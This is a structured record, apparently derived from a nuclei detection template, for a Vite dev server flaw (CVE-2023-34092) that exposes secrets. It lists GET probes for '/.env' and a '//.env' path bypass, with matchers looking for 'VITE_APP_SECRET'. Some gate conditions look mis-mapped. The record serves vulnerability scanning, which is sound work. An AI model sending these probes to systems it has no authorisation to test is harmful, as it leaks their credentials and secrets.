# Slot: 7acaeb0dd7988ee1
## Domain
security/nuclei/high

## Invariant
Vite Dev Server - Information Exposure

## Context
tags: cve, cve2023, env, vite, exposure, bypass
cwe: CWE-50
provenance: nuclei-templates/http/cves/2023/CVE-2023-34092.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/.env']
- mimic:http_request method=GET paths=['{{BaseURL}}//.env']

## Gate
- status part=body values=[403] cond=or
- word part=body values=['VITE_APP_SECRET'] cond=or
- status part=body values=[200] cond=or

## Embedding
8e/8/CfyCQn7DgXxEQYPHPvxAQUEChPm7wkCCPzaBvz2+///7Pb1AgMB4fvr9wgCA/sP9/QP//QUCAIKDQ7XEwAKCekCDPkF8h4f/wcFDusDBPoEBf8EHxz97+waAOkIEvL7f+YK+QsR9/X5/f8L+g/yCAAPCgH3AfodAv8OCBv+DQgG+Ar/A/30CfMJC/To9Rf1FAHYASLmAuoDD/r4/Qvw/Dv/4fIeDPL/AwDwC/79C/4F9+z7FP7+8AsOB+jz9wL4AvsA+9gbAP0M6AH76/fy+P4H/fb79hoRBO/775T7BAr89QT4BgIMCu7R/vsa8vkFBP32BhcPJwL4CAgHDej+APcY8/UEBPPfDOIBDf/zCBICGhbz5Qb69gz96vP9/Qr1Iu31KQDz+gTq9gD8/Pb8DvsX+/cR/Pby8OcY+6UAHQbz9wfo9QAFBvgF+yUMAvrx+fw7CPYA7Rr8C/YCCgL4DgD5BfQF/wEMCPEO9xb2DAX+/h4MAvcCFQr4Chn6

## Metadata
- source: marked
- severity: high
